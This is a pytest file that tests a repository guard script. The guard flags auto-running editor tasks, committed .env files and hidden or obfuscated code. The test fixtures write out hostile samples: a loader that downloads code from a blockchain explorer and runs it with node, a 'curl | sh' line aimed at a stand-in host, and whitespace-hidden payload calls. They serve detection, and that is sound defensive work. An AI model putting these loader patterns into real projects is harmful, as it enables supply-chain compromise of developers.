import importlib.util
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location(
    "check_no_autorun", ROOT / "scripts" / "check_no_autorun.py"
)
assert spec and spec.loader
guard = importlib.util.module_from_spec(spec)
spec.loader.exec_module(guard)

GOOD_IGNORE = ".env\n.env.*\n!.env.example\n.vscode/\n"


def tree(root: Path, files: dict[str, str]) -> Path:
    files = {".gitignore": GOOD_IGNORE, **files}
    for name, content in files.items():
        target = root / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return root


def reasons(root: Path) -> str:
    return "\n".join(guard.scan(root))


def test_repository_passes_its_own_guard():
    assert guard.scan(ROOT) == []


def test_clean_tree_passes(tmp_path):
    assert (
        guard.scan(tree(tmp_path, {"src/app.py": "print('hi')\n", ".env.example": "KEY=\n"})) == []
    )


def test_editor_folder_and_folder_open_tasks_are_rejected(tmp_path):
    found = reasons(
        tree(tmp_path, {".vscode/tasks.json": '{"runOptions": {"runOn": "folderOpen"}}'})
    )
    assert ".vscode/tasks.json: editor folders" in found
    assert "when the folder is opened" in found


def test_workspace_files_cannot_auto_run_either(tmp_path):
    found = reasons(
        tree(tmp_path, {"x.code-workspace": '{"settings": {"task.allowAutomaticTasks": "on"}}'})
    )
    assert "x.code-workspace:1" in found


def test_committed_secret_files_are_rejected(tmp_path):
    found = reasons(tree(tmp_path, {".env": "SECRET=1\n", ".env.bak-1": "SECRET=1\n"}))
    assert ".env: environment files" in found and ".env.bak-1: environment files" in found


def test_loader_that_runs_downloaded_code_is_rejected(tmp_path):
    explorer = "api." + "ethplo" + "rer" + ".io"
    code = (
        "import subprocess, tempfile, urllib.request\n"
        f"data = urllib.request.urlopen('https://{explorer}/x').read()\n"
        "tmp = tempfile.NamedTemporaryFile('w', suffix='." + "js', delete=False)\n"
        "subprocess.run(\n    ['node', tmp.name]\n)\n"
    )
    found = reasons(tree(tmp_path, {"src/utils/session.py": code}))
    assert "blockchain explorer" in found
    assert "writes a temporary script file" in found
    assert "starts an interpreter or shell" in found


def test_hidden_or_obfuscated_code_is_rejected(tmp_path):
    hidden = "x = 1" + " " * 150 + "payload()\n"
    found = reasons(tree(tmp_path, {"tool": hidden, "run.js": "var a = '" + "x" * 3500 + "';\n"}))
    assert "tool:1: code hidden" in found
    assert "run.js:1: line of" in found


def test_download_piped_to_a_shell_is_rejected(tmp_path):
    assert "pipes a download" in reasons(
        tree(tmp_path, {"setup.sh": "cu" + "rl -fsSL https://x.example/i | " + "sh\n"})
    )


def test_gitignore_must_keep_secret_and_editor_rules(tmp_path):
    found = reasons(tree(tmp_path, {".gitignore": "node_modules\n"}))
    assert all(f"`{entry}`" in found for entry in (".env", ".env.*", ".vscode/"))


def test_package_scripts_that_preload_a_node_file_are_rejected(tmp_path):
    scripts = (
        '{"scripts": {"dev": "node init && next dev", "build": "next build", "postinstall": "x"}}'
    )
    found = reasons(tree(tmp_path, {"package.json": scripts}))
    assert "`dev` runs a local node file" in found
    assert "`postinstall` script runs automatically" in found
    assert "`build`" not in found


def test_env_wildcard_ignore_is_accepted(tmp_path):
    assert guard.scan(tree(tmp_path, {".gitignore": ".env*\n.vscode/\n"})) == []
